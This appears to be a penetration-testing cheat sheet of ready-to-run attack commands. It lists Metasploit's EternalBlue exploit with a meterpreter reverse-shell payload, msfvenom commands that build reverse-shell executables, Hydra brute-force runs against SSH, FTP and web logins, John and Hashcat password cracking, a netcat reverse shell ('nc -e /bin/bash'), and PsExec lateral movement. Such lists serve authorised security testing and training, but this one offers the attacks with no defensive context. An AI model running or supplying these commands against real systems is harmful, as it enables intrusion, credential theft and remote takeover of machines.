
```
# Metasploit
msfconsole
  search <exploit name>
  use exploit/windows/smb/ms17_010_eternalblue
  set RHOSTS target
  set LHOST <your ip>
  set PAYLOAD windows/x64/meterpreter/reverse_tcp
  exploit

# msfvenom — payload generation
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f exe -o payload.exe
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f elf -o payload.elf

# Hydra — brute force
hydra -l admin -P rockyou.txt target ssh
hydra -L users.txt -P passwords.txt target ftp
hydra -l admin -P wordlist.txt target http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect"

# John the Ripper
john --wordlist=rockyou.txt hashes.txt
john --show hashes.txt

# Hashcat
hashcat -m 0 -a 0 hash.txt rockyou.txt       # MD5
hashcat -m 1000 -a 0 hash.txt rockyou.txt    # NTLM

# netcat
nc -lvnp 4444                   # listener
nc target 4444                  # connect
nc -e /bin/bash target 4444     # reverse shell (if -e supported)

# PsExec (Windows lateral movement, via Metasploit or Impacket)
psexec.py domain/user:password@target
```